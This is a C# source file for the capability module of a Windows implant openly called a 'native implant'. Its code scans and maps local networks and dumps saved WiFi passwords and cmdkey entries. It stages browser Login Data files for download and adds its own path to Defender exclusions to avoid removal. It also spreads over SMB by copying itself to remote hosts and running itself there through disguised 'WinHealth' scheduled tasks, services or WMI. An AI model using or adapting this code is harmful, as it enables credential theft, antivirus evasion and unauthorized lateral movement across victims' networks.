// 倚天剑 C# 原生植入体：内置能力包（Packs）。
//
// Python 轨的能力包是运行时下发的 Python 源码，靠 exec() 注入到内存。C# 是
// 静态编译产物，没有解释器，无法运行时注入代码，这是控制台「能力包」面板在
// C# 会话上点「下发」必然失败的根本原因。
//
// 所以 C# 轨换一条路：把同等能力直接编进产物。代价约 +14KB（63KB → 77KB），
// 换来「能力包」面板在两条轨上语义一致，操作员看到什么命令两条轨就都有什么
// 命令，不用记哪条轨支持什么。
//
// 与 Python 包的对应关系
//   net    → portscan / arp / netstat / route
//   cred   → wifi / cmdkey / browser
//   av     → av / firewall / defender / exclude
//   ui     → msgbox / open / wallpaper
//   spread → lan / smb          （usb 已由 Executor.CmdUsb 提供）
//   reg    → regread / regwrite / regdel
//
// 语言限制：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof。

using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static class Packs
    {
        // ======================================================== 参数助手 ==
        static string Str(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int Int(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static void Out(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 0);
        }

        static void Fail(Executor.EmitFn emit, string s)
        {
            emit(Encoding.UTF8.GetBytes(s), true, 3);
        }

        // ============================================================ net ==
        /// <summary>并发端口扫描。host=IP 或留空扫本机 /24，ports=逗号分隔。</summary>
        public static void PortScan(string cwd, Dictionary<string, object> args,
                                    Executor.EmitFn emit)
        {
            string host = Str(args, "host", "").Trim();
            string ports = Str(args, "ports",
                "21,22,23,80,135,139,443,445,1433,3306,3389,5985,8080");
            int timeoutMs = Int(args, "timeout_ms", 400);

            var plist = new List<int>();
            foreach (string p in ports.Split(','))
            {
                int v;
                if (int.TryParse(p.Trim(), out v) && v > 0 && v < 65536) plist.Add(v);
            }
            if (plist.Count == 0) { Fail(emit, "ports 参数为空\n"); return; }

            var targets = new List<string>();
            if (host.Length > 0)
            {
                targets.Add(host);
            }
            else
            {
                // 留空时扫本机所在的 /24，只扫 254 个地址。
                // 不做 /16 之类的大网段，避免把目标网络打满。
                string self = Util.PrimaryIp();
                if (self.Length == 0) { Fail(emit, "无法确定本机 IP，请用 host= 指定\n"); return; }
                string b = self.Substring(0, self.LastIndexOf('.'));
                for (int i = 1; i < 255; i++) targets.Add(b + "." + i);
            }

            var results = new List<string>();
            var lockObj = new object();

            ThreadStart probe = null;
            probe = delegate ()
            {
                // 线程内闭包需要独立变量，这里用 Queue 取任务
            };
            // C# 5 的闭包在循环变量上有坑，改用显式 Queue + 固定线程数
            var queue = new Queue<string>(targets);
            int workers = Math.Min(64, Math.Max(1, targets.Count));
            var threads = new List<Thread>();
            for (int w = 0; w < workers; w++)
            {
                var t = new Thread(delegate ()
                {
                    while (true)
                    {
                        string ip;
                        lock (queue)
                        {
                            if (queue.Count == 0) return;
                            ip = queue.Dequeue();
                        }
                        var opened = new List<int>();
                        foreach (int port in plist)
                        {
                            var s = new Socket(AddressFamily.InterNetwork,
                                               SocketType.Stream, ProtocolType.Tcp);
                            try
                            {
                                s.ReceiveTimeout = timeoutMs;
                                IAsyncResult ar = s.BeginConnect(ip, port, null, null);
                                if (ar.AsyncWaitHandle.WaitOne(timeoutMs, false) && s.Connected)
                                    opened.Add(port);
                            }
                            catch (Exception) { }
                            finally { try { s.Close(); } catch (Exception) { } }
                        }
                        if (opened.Count > 0)
                        {
                            var sb2 = new StringBuilder();
                            sb2.Append(ip.PadRight(16)).Append("  ");
                            for (int i = 0; i < opened.Count; i++)
                            {
                                if (i > 0) sb2.Append(",");
                                sb2.Append(opened[i]);
                            }
                            lock (lockObj) { results.Add(sb2.ToString()); }
                        }
                    }
                });
                t.IsBackground = true;
                threads.Add(t);
                t.Start();
            }
            foreach (Thread t in threads) t.Join();

            var sb = new StringBuilder();
            sb.Append("扫描 ").Append(targets.Count).Append(" 个目标，端口 ").Append(ports).Append("\n\n");
            results.Sort();
            foreach (string line in results) sb.Append(line).Append("\n");
            if (results.Count == 0) sb.Append("无存活目标\n");
            Out(emit, sb.ToString());
        }

        public static void Arp(string cwd, Dictionary<string, object> args,
                               Executor.EmitFn emit)
        {
            Out(emit, Util.RunCapture("arp.exe", "-a", 15000));
        }

        public static void Netstat(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            Out(emit, Util.RunCapture("netstat.exe", "-ano", 20000));
        }

        public static void Route(string cwd, Dictionary<string, object> args,
                                 Executor.EmitFn emit)
        {
            Out(emit, Util.RunCapture("route.exe", "print", 15000));
        }

        // =========================================================== cred ==
        /// <summary>导出已保存的 WiFi 密码。需管理员权限才有明文。</summary>
        public static void Wifi(string cwd, Dictionary<string, object> args,
                                Executor.EmitFn emit)
        {
            string prof = Util.RunCapture("netsh.exe", "wlan show profiles", 20000);
            var names = new List<string>();
            foreach (string raw in prof.Split('\n'))
            {
                string line = raw.Trim();
                int idx = line.IndexOf(':');
                if (idx <= 0) continue;
                if (line.IndexOf("All User Profile") >= 0 ||
                    line.IndexOf("所有用户配置文件") >= 0)
                {
                    string n = line.Substring(idx + 1).Trim();
                    if (n.Length > 0) names.Add(n);
                }
            }
            if (names.Count == 0) { Out(emit, "没有已保存的 WiFi 配置\n"); return; }

            var sb = new StringBuilder();
            foreach (string name in names)
            {
                string outText = Util.RunCapture("netsh.exe",
                    "wlan show profile name=\"" + name + "\" key=clear", 15000);
                string key = "";
                foreach (string raw in outText.Split('\n'))
                {
                    string line = raw.Trim();
                    int idx = line.IndexOf(':');
                    if (idx <= 0) continue;
                    if (line.IndexOf("Key Content") >= 0 || line.IndexOf("关键内容") >= 0)
                    {
                        key = line.Substring(idx + 1).Trim();
                        break;
                    }
                }
                sb.Append(name.PadRight(30)).Append("  ");
                sb.Append(key.Length > 0 ? key : "<无密码或需管理员>").Append("\n");
            }
            Out(emit, sb.ToString());
        }

        public static void Cmdkey(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            Out(emit, Util.RunCapture("cmdkey.exe", "/list", 15000));
        }

        /// <summary>
        /// 导出浏览器登录数据。
        /// C# 轨不带 SQLite 驱动，无法直接解析 Login Data，
        /// 所以把文件复制到临时目录并列出账号条数靠 Python 轨补。
        /// </summary>
        public static void Browser(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string stage = Path.Combine(Path.GetTempPath(), "yj_creds");
            try { Directory.CreateDirectory(stage); }
            catch (Exception) { }

            var cands = new string[,]
            {
                { "Chrome", Path.Combine(local, @"Google\Chrome\User Data\Default\Login Data") },
                { "Edge", Path.Combine(local, @"Microsoft\Edge\User Data\Default\Login Data") },
                { "Brave", Path.Combine(local, @"BraveSoftware\Brave-Browser\User Data\Default\Login Data") },
                { "Chrome_LocalState", Path.Combine(local, @"Google\Chrome\User Data\Local State") },
                { "Edge_LocalState", Path.Combine(local, @"Microsoft\Edge\User Data\Local State") },
            };

            var found = new List<string>();
            for (int i = 0; i < cands.GetLength(0); i++)
            {
                string name = cands[i, 0];
                string path = cands[i, 1];
                if (!File.Exists(path)) continue;
                string dst = Path.Combine(stage, name.Replace(" ", "_"));
                try
                {
                    File.Copy(path, dst, true);
                    var fi = new FileInfo(dst);
                    found.Add(name + " -> " + dst + " (" + fi.Length + " B)");
                }
                catch (Exception ex)
                {
                    found.Add(name + ": 复制失败 " + ex.Message);
                }
            }
            if (found.Count == 0) { Out(emit, "未找到浏览器登录数据\n"); return; }
            var sb = new StringBuilder();
            sb.Append("已落地到 ").Append(stage).Append("：\n");
            foreach (string s in found) sb.Append("  ").Append(s).Append("\n");
            sb.Append("\n解析密码需 DPAPI 解密，用 download 命令把文件拉回服务端处理。\n");
            Out(emit, sb.ToString());
        }

        // ============================================================= av ==
        public static void Av(string cwd, Dictionary<string, object> args,
                              Executor.EmitFn emit)
        {
            string ps = "Get-CimInstance -Namespace root/SecurityCenter2 " +
                        "-ClassName AntiVirusProduct | " +
                        "Select-Object displayName,productState,pathToSignedProductExe | Format-List";
            Out(emit, Util.RunCapture("powershell.exe",
                "-NoProfile -ExecutionPolicy Bypass -Command \"" + ps + "\"", 30000));
        }

        public static void Firewall(string cwd, Dictionary<string, object> args,
                                    Executor.EmitFn emit)
        {
            Out(emit, Util.RunCapture("netsh.exe", "advfirewall show allprofiles", 20000));
        }

        public static void Defender(string cwd, Dictionary<string, object> args,
                                    Executor.EmitFn emit)
        {
            string ps = "Get-MpComputerStatus | Select-Object AMServiceEnabled," +
                        "AntispywareEnabled,AntivirusEnabled,RealTimeProtectionEnabled," +
                        "AntivirusSignatureLastUpdated | Format-List";
            Out(emit, Util.RunCapture("powershell.exe",
                "-NoProfile -ExecutionPolicy Bypass -Command \"" + ps + "\"", 30000));
        }

        /// <summary>
        /// Defender 排除项管理。
        ///   exclude action=list                       查看现有排除
        ///   exclude action=add path=C:\x proc=a.exe   加入排除（需管理员）
        ///   exclude action=remove path=C:\x           移除排除（需管理员）
        /// 留空 action 时默认 add 本进程自身路径：上线后第一件事就是把自己
        /// 放进白名单，避免下一轮扫描被删。
        /// </summary>
        public static void Exclude(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string action = Str(args, "action", "").Trim().ToLowerInvariant();
            if (action.Length == 0)
                action = (args != null && args.ContainsKey("path")) ? "add" : "list";

            string path = Str(args, "path", "").Trim();
            string proc = Str(args, "proc", "").Trim();

            if (action == "list")
            {
                string ps = "Write-Output '--- 路径排除 ---'; " +
                            "(Get-MpPreference).ExclusionPath; " +
                            "Write-Output '--- 进程排除 ---'; " +
                            "(Get-MpPreference).ExclusionProcess; " +
                            "Write-Output '--- 扩展名排除 ---'; " +
                            "(Get-MpPreference).ExclusionExtension";
                Out(emit, Util.RunCapture("powershell.exe",
                    "-NoProfile -ExecutionPolicy Bypass -Command \"" + ps + "\"", 30000));
                return;
            }

            if (!Evasion.IsElv())
            {
                Fail(emit, "需要管理员权限才能修改 Defender 排除项\n" +
                           "（当前是普通用户，Defender 会拒绝写入）\n");
                return;
            }

            var cmds = new StringBuilder();
            if (action == "add")
            {
                if (path.Length == 0 && proc.Length == 0)
                {
                    // 默认排除自己：最常用，省得每次手输路径
                    // Self() 优先，避免 pebmask 之后拿到 svchost 假路径
                    path = Executor.Self();
                    if (path.Length == 0) path = Util.SelfPath();
                    if (path.Length == 0) { Fail(emit, "拿不到自身路径，请用 path= 指定\n"); return; }
                }
                if (path.Length > 0)
                    cmds.Append("Add-MpPreference -ExclusionPath '")
                         .Append(path.Replace("'", "''")).Append("'; ");
                if (proc.Length > 0)
                    cmds.Append("Add-MpPreference -ExclusionProcess '")
                         .Append(proc.Replace("'", "''")).Append("'; ");
                // 顺手把实时监控的常见拦截项放宽（可选，失败不影响主流程）
                cmds.Append("Set-MpPreference -DisableRealtimeMonitoring $false -ErrorAction SilentlyContinue; ");
                cmds.Append("Write-Output 'done'");
            }
            else if (action == "remove")
            {
                if (path.Length > 0)
                    cmds.Append("Remove-MpPreference -ExclusionPath '")
                         .Append(path.Replace("'", "''")).Append("'; ");
                if (proc.Length > 0)
                    cmds.Append("Remove-MpPreference -ExclusionProcess '")
                         .Append(proc.Replace("'", "''")).Append("; ");
                if (path.Length == 0 && proc.Length == 0)
                {
                    Fail(emit, "remove 需要 path= 或 proc=\n");
                    return;
                }
                cmds.Append("Write-Output 'done'");
            }
            else
            {
                Fail(emit, "未知 action: " + action + "（可用 list / add / remove）\n");
                return;
            }

            string res = Util.RunCapture("powershell.exe",
                "-NoProfile -ExecutionPolicy Bypass -Command \"" + cmds + "\"", 40000);
            var sb = new StringBuilder();
            sb.Append("[").Append(action).Append("] ")
              .Append(path.Length > 0 ? path : proc).Append("\n");
            sb.Append(res.Trim().Length > 0 ? res : "（无输出）").Append("\n");
            if (res.IndexOf("done") >= 0)
            {
                sb.Append("--- 当前排除列表 ---\n");
                sb.Append(Util.RunCapture("powershell.exe",
                    "-NoProfile -ExecutionPolicy Bypass -Command \"(Get-MpPreference).ExclusionPath\"",
                    20000));
            }
            Out(emit, sb.ToString());
        }

        // ============================================================= ui ==
        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        static extern int MessageBoxW(IntPtr hWnd, string text, string caption, uint type);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        static extern bool SystemParametersInfoW(uint action, uint param,
                                                 string vparam, uint winini);

        public static void Msgbox(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            string text = Str(args, "text", "系统提示");
            string caption = Str(args, "caption", "Windows");
            MessageBoxW(IntPtr.Zero, text, caption, 0x40);
            Out(emit, "已弹出消息框\n");
        }

        public static void Open(string cwd, Dictionary<string, object> args,
                                Executor.EmitFn emit)
        {
            string url = Str(args, "url", "");
            if (url.Length == 0) { Fail(emit, "缺少 url=\n"); return; }
            try
            {
                Process.Start(new ProcessStartInfo(url) { UseShellExecute = true });
                Out(emit, "已打开 " + url + "\n");
            }
            catch (Exception ex) { Fail(emit, "打开失败: " + ex.Message + "\n"); }
        }

        public static void Wallpaper(string cwd, Dictionary<string, object> args,
                                     Executor.EmitFn emit)
        {
            string path = Str(args, "path", "");
            if (path.Length == 0 || !File.Exists(path))
            {
                Fail(emit, "缺少有效的 path=\n");
                return;
            }
            bool ok = SystemParametersInfoW(20, 0, path, 3);
            Out(emit, ok ? "壁纸已更换\n" : "更换失败\n");
        }

        // ========================================================= spread ==
        /// <summary>扫本机 /24 网段存活主机（按 445/135/80/22 判定）。</summary>
        public static void Lan(string cwd, Dictionary<string, object> args,
                               Executor.EmitFn emit)
        {
            string self = Util.PrimaryIp();
            if (self.Length == 0) { Fail(emit, "无法确定本机 IP\n"); return; }
            string b = self.Substring(0, self.LastIndexOf('.'));
            int[] probePorts = new int[] { 445, 135, 80, 22, 3389 };
            int timeoutMs = Int(args, "timeout_ms", 300);

            var queue = new Queue<string>();
            for (int i = 1; i < 255; i++) queue.Enqueue(b + "." + i);
            var hits = new List<string>();
            var lockObj = new object();

            int workers = 64;
            var threads = new List<Thread>();
            for (int w = 0; w < workers; w++)
            {
                var t = new Thread(delegate ()
                {
                    while (true)
                    {
                        string ip;
                        lock (queue)
                        {
                            if (queue.Count == 0) return;
                            ip = queue.Dequeue();
                        }
                        var opened = new List<int>();
                        foreach (int port in probePorts)
                        {
                            var s = new Socket(AddressFamily.InterNetwork,
                                               SocketType.Stream, ProtocolType.Tcp);
                            try
                            {
                                IAsyncResult ar = s.BeginConnect(ip, port, null, null);
                                if (ar.AsyncWaitHandle.WaitOne(timeoutMs, false) && s.Connected)
                                    opened.Add(port);
                            }
                            catch (Exception) { }
                            finally { try { s.Close(); } catch (Exception) { } }
                        }
                        if (opened.Count > 0)
                        {
                            var sb2 = new StringBuilder();
                            sb2.Append(ip.PadRight(16)).Append("  ");
                            for (int i = 0; i < opened.Count; i++)
                            {
                                if (i > 0) sb2.Append(",");
                                sb2.Append(opened[i]);
                            }
                            lock (lockObj) { hits.Add(sb2.ToString()); }
                        }
                    }
                });
                t.IsBackground = true;
                threads.Add(t);
                t.Start();
            }
            foreach (Thread t in threads) t.Join();

            var sb = new StringBuilder();
            sb.Append("网段 ").Append(b).Append(".0/24 存活主机 ").Append(hits.Count).Append(" 台\n\n");
            hits.Sort();
            foreach (string h in hits) sb.Append(h).Append("\n");
            if (hits.Count == 0) sb.Append("无存活目标\n");
            Out(emit, sb.ToString());
        }

        /// <summary>凭据复用 + 远程执行，method=auto|schtasks|sc|wmi。</summary>
        public static void Smb(string cwd, Dictionary<string, object> args,
                               Executor.EmitFn emit)
        {
            string host = Str(args, "host", "").Trim();
            string user = Str(args, "user", "").Trim();
            string pass = Str(args, "pass", "");
            string method = Str(args, "method", "auto").Trim();
            if (host.Length == 0) { Fail(emit, "缺少 host=\n"); return; }
            var notes = new StringBuilder();
            bool ok = SmbDeploy(host, user, pass, method, notes);
            notes.Append(ok ? "SMB 横向成功\n" : "SMB 横向失败\n");
            Out(emit, notes.ToString());
        }

        public static bool SmbDeploy(string host, string user, string pass,
                                     string method, StringBuilder notes)
        {
            string self = Executor.Self();
            if (self.Length == 0) self = Util.SelfPath();
            if (self.Length == 0) { notes.Append("拿不到自身路径\n"); return false; }
            bool hasCred = user.Length > 0 || pass.Length > 0;
            string useOut;
            if (hasCred)
                useOut = Util.RunCapture("net.exe",
                    "use \\\\" + host + "\\IPC$ /user:" + user + " \"" + pass + "\"", 20000);
            else
                useOut = Util.RunCapture("net.exe", "use \\\\" + host + "\\IPC$", 20000);
            notes.Append("net use: ").Append(useOut.Trim()).Append("\n");

            string token = Guid.NewGuid().ToString("N").Substring(0, 8);
            string localName = "w" + token + ".exe";
            string remoteExe = "\\\\" + host + "\\C$\\Windows\\Temp\\" + localName;
            string localPath = "C:\\Windows\\Temp\\" + localName;
            try
            {
                File.Copy(self, remoteExe, true);
                notes.Append("已投放: ").Append(remoteExe).Append("\n");
            }
            catch (Exception ex)
            {
                notes.Append("投放失败: ").Append(ex.Message).Append("\n");
                return false;
            }

            string order = (method == null || method.Length == 0) ? "auto" : method;
            if (order == "auto") order = "schtasks,sc,wmi";
            bool ok = false;
            foreach (string raw in order.Split(','))
            {
                string m = raw.Trim().ToLowerInvariant();
                if (m == "schtasks")
                {
                    string tn = "WinHealth" + token;
                    string oc;
                    int rc = Util.RunExit("schtasks.exe",
                        "/create /s " + host + " /tn " + tn + " /tr \"" + localPath +
                        "\" /sc onlogon /f", 20000, out oc);
                    notes.Append("schtasks create rc=").Append(rc).Append(" ").Append(oc.Trim()).Append("\n");
                    rc = Util.RunExit("schtasks.exe", "/run /s " + host + " /tn " + tn, 20000, out oc);
                    notes.Append("schtasks run rc=").Append(rc).Append(" ").Append(oc.Trim()).Append("\n");
                    if (rc == 0) { ok = true; break; }
                }
                else if (m == "sc")
                {
                    string svc = "WinHealth" + token;
                    string oc;
                    int rc = Util.RunExit("sc.exe",
                        "\\\\" + host + " create " + svc + " binPath= \"" + localPath +
                        "\" start= demand", 20000, out oc);
                    notes.Append("sc create rc=").Append(rc).Append(" ").Append(oc.Trim()).Append("\n");
                    if (rc == 0)
                    {
                        rc = Util.RunExit("sc.exe", "\\\\" + host + " start " + svc, 20000, out oc);
                        notes.Append("sc start rc=").Append(rc).Append(" ").Append(oc.Trim()).Append("\n");
                        if (rc == 0) { ok = true; break; }
                    }
                }
                else if (m == "wmi")
                {
                    string oc;
                    int rc = Util.RunExit("wmic.exe",
                        "/node:" + host + " process call create \"" + localPath + "\"", 20000, out oc);
                    notes.Append("wmic rc=").Append(rc).Append(" ").Append(oc.Trim()).Append("\n");
                    if (rc == 0 && (oc.IndexOf("ReturnValue = 0", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                    oc.IndexOf("Successful", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                    oc.IndexOf("成功", StringComparison.Ordinal) >= 0))
                    { ok = true; break; }
                }
            }
            if (hasCred)
                Util.RunCapture("net.exe", "use \\\\" + host + "\\IPC$ /delete /y", 8000);
            return ok;
        }

        // ============================================================ reg ==
        static RegistryKey OpenKey(string path, bool write)
        {
            string[] roots = path.Split(new char[] { '\\' }, 2);
            RegistryKey root;
            string head = roots[0].ToUpperInvariant();
            if (head == "HKLM" || head == "HKEY_LOCAL_MACHINE") root = Registry.LocalMachine;
            else if (head == "HKCU" || head == "HKEY_CURRENT_USER") root = Registry.CurrentUser;
            else if (head == "HKCR" || head == "HKEY_CLASSES_ROOT") root = Registry.ClassesRoot;
            else if (head == "HKU" || head == "HKEY_USERS") root = Registry.Users;
            else if (head == "HKCC" || head == "HKEY_CURRENT_CONFIG") root = Registry.CurrentConfig;
            else throw new ArgumentException("未知根键: " + roots[0]);
            if (roots.Length < 2) return root;
            return write ? root.CreateSubKey(roots[1]) : root.OpenSubKey(roots[1], false);
        }

        public static void RegRead(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string key = Str(args, "key", "");
            string name = Str(args, "name", "");
            if (key.Length == 0) { Fail(emit, "缺少 key=\n"); return; }
            try
            {
                using (RegistryKey k = OpenKey(key, false))
                {
                    if (k == null) { Fail(emit, "键不存在: " + key + "\n"); return; }
                    var sb = new StringBuilder();
                    if (name.Length > 0)
                    {
                        object v = k.GetValue(name);
                        sb.Append(name).Append(" = ")
                          .Append(v == null ? "<不存在>" : v.ToString()).Append("\n");
                    }
                    else
                    {
                        foreach (string n in k.GetValueNames())
                        {
                            object v = k.GetValue(n);
                            sb.Append(n.PadRight(32)).Append("  ")
                              .Append(v == null ? "" : v.ToString()).Append("\n");
                        }
                        foreach (string n in k.GetSubKeyNames())
                            sb.Append(n).Append("\\\n");
                    }
                    Out(emit, sb.ToString());
                }
            }
            catch (Exception ex) { Fail(emit, "读取失败: " + ex.Message + "\n"); }
        }

        public static void RegWrite(string cwd, Dictionary<string, object> args,
                                    Executor.EmitFn emit)
        {
            string key = Str(args, "key", "");
            string name = Str(args, "name", "");
            string value = Str(args, "value", "");
            if (key.Length == 0 || name.Length == 0)
            {
                Fail(emit, "需要 key= 和 name=\n");
                return;
            }
            try
            {
                using (RegistryKey k = OpenKey(key, true))
                {
                    k.SetValue(name, value, RegistryValueKind.String);
                }
                Out(emit, "已写入 " + key + "\\" + name + "\n");
            }
            catch (Exception ex) { Fail(emit, "写入失败: " + ex.Message + "\n"); }
        }

        public static void RegDel(string cwd, Dictionary<string, object> args,
                                  Executor.EmitFn emit)
        {
            string key = Str(args, "key", "");
            string name = Str(args, "name", "");
            if (key.Length == 0) { Fail(emit, "缺少 key=\n"); return; }
            try
            {
                using (RegistryKey k = OpenKey(key, true))
                {
                    if (name.Length > 0) k.DeleteValue(name, false);
                    else
                    {
                        string[] roots = key.Split(new char[] { '\\' }, 2);
                        if (roots.Length == 2)
                        {
                            using (RegistryKey parent = OpenKey(roots[0], true))
                            {
                                parent.DeleteSubKeyTree(roots[1], false);
                            }
                        }
                    }
                }
                Out(emit, "已删除\n");
            }
            catch (Exception ex) { Fail(emit, "删除失败: " + ex.Message + "\n"); }
        }

        // ======================================================= 能力清单 ==
        /// <summary>内置命令清单，供 extend 命令回报给操作员。</summary>
        public static readonly string[] Builtin =
        {
            "portscan", "arp", "netstat", "route",
            "wifi", "cmdkey", "browser",
            "av", "firewall", "defender", "exclude",
            "msgbox", "open", "wallpaper",
            "lan", "smb",
            "regread", "regwrite", "regdel",
        };

        public static string Describe()
        {
            var sb = new StringBuilder();
            sb.Append("C# 植入体能力已全部内置（无需下发能力包）：\n");
            sb.Append("  net    : portscan / arp / netstat / route\n");
            sb.Append("  cred   : wifi / cmdkey / browser\n");
            sb.Append("  av     : av / firewall / defender / exclude\n");
            sb.Append("  ui     : msgbox / open / wallpaper\n");
            sb.Append("  spread : lan / smb（usb 见 Executor 内置命令）\n");
            sb.Append("  reg    : regread / regwrite / regdel\n");
            sb.Append("直接在下发时指定 cmd 即可，例如: portscan host=192.168.1.10\n");
            return sb.ToString();
        }
    }
}
